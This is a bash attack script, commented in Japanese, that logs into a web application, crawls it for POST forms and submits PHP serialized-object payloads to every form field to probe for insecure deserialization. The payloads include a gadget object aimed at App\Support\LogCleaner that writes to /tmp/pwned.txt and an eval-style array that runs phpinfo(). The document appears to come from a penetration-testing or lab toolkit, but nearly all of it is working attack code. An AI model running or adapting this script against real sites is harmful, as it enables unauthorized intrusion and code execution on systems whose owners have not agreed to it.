#!/bin/bash
# 安全でないデシリアライゼーション
# クロールで発見したPOSTフォームのフィールドにシリアライズペイロードを送信

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== 安全でないデシリアライゼーション ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: クロールしてPOSTフォームを発見
log "Step1: サイトをクロールしてPOSTフォームを発見..."
if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

POST_ENDPOINTS=()
log "Step2: POSTフォームとそのフィールドを収集..."
while IFS= read -r path; do
    BODY=$(get "$path")
    HAS_POST=$(echo "$BODY" | grep -ciE "<form[^>]+method=[\"']?post[\"']?")
    if [ "$HAS_POST" -gt 0 ]; then
        ACTION=$(echo "$BODY" | grep -oP "<form[^>]+method=[\"']?post[\"']?[^>]*>" | grep -oP 'action="\K[^"]+' | strip_origin | head -1)
        FIELDS=$(echo "$BODY" | grep -oP '<(input|textarea)[^>]+name="\K[^"]+' | sort -u | tr '\n' ' ')
        ok "POSTフォーム発見: $path → action=$ACTION fields=[$FIELDS]"
        # form_data / data / payload / content 系のフィールドがあるものを優先
        if echo "$FIELDS" | grep -qiE "form_data|payload|data|content|body|value"; then
            ok "  → シリアライズ候補フィールドあり"
            [ -n "$ACTION" ] && POST_ENDPOINTS+=("$ACTION|$path") || POST_ENDPOINTS+=("$path|$path")
        fi
    fi
    sleep 0.1
done < <(head -50 "$DISCOVERED_URLS" 2>/dev/null)
sleep_delay

# クロールで見つからなければワークフロー申請をフォールバックで試す
if [ ${#POST_ENDPOINTS[@]} -eq 0 ]; then
    log "クロールで未発見。ワークフロー申請エンドポイントを試行..."
    TEMPLATES_BODY=$(get "/workflow/templates")
    TEMPLATE_ID=$(echo "$TEMPLATES_BODY" | grep -oP '/workflow/applications/create/\K\d+' | head -1)
    if [ -n "$TEMPLATE_ID" ]; then
        ok "テンプレートID: $TEMPLATE_ID"
        POST_ENDPOINTS+=("/workflow/applications|/workflow/applications/create/$TEMPLATE_ID")
    else
        warn "テンプレートなし"
    fi
fi
sleep_delay

# シリアライズペイロード
PAYLOADS=(
    'O:22:"App\Support\LogCleaner":2:{s:7:"logPath";s:15:"/tmp/pwned.txt";s:6:"action";s:6:"rotate";}'
    'a:2:{s:4:"type";s:4:"eval";s:4:"data";s:10:"phpinfo();";}'
    'O:8:"stdClass":1:{s:4:"test";s:4:"data";}'
)

# Step3: 発見したフォームの各フィールドにペイロードを送信
for entry in $(printf '%s\n' "${POST_ENDPOINTS[@]}" | sort -u | head -5); do
    POST_ACTION=$(echo "$entry" | cut -d'|' -f1)
    FORM_PAGE=$(echo "$entry" | cut -d'|' -f2)
    log "対象: $POST_ACTION (フォームページ: $FORM_PAGE)"

    BODY=$(get "$FORM_PAGE")
    CSRF=$(echo "$BODY" | grep -oP 'name="_token" value="\K[^"]+' | head -1)
    [ -z "$CSRF" ] && CSRF=$(get_csrf "/dashboard")

    # フォームの全フィールド名を取得
    ALL_FIELDS=$(echo "$BODY" | grep -oP '<(input|textarea|select)[^>]+name="\K[^"]+' | grep -v "_token" | sort -u)
    ok "フィールド: $(echo "$ALL_FIELDS" | tr '\n' ' ')"

    # 通常のリクエストをまず送信（ベースライン）
    NORMAL_DATA="_token=$CSRF"
    for field in $ALL_FIELDS; do
        NORMAL_DATA="${NORMAL_DATA}&${field}=normal_value"
    done
    NORMAL_STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL$POST_ACTION" \
        -d "$NORMAL_DATA")
    ok "通常リクエスト: HTTP $NORMAL_STATUS"
    sleep_delay

    # 各フィールドにシリアライズペイロードを送信
    for field in $ALL_FIELDS; do
        for payload in "${PAYLOADS[@]}"; do
            CSRF=$(get_csrf "$FORM_PAGE")
            STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
                -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
                -X POST "$BASE_URL$POST_ACTION" \
                -d "_token=$CSRF" \
                --data-urlencode "${field}=${payload}")
            ok "payload → ${field}: HTTP $STATUS"
            sleep 0.3
        done
    done
    sleep_delay
done

log "デシリアライゼーション攻撃完了"
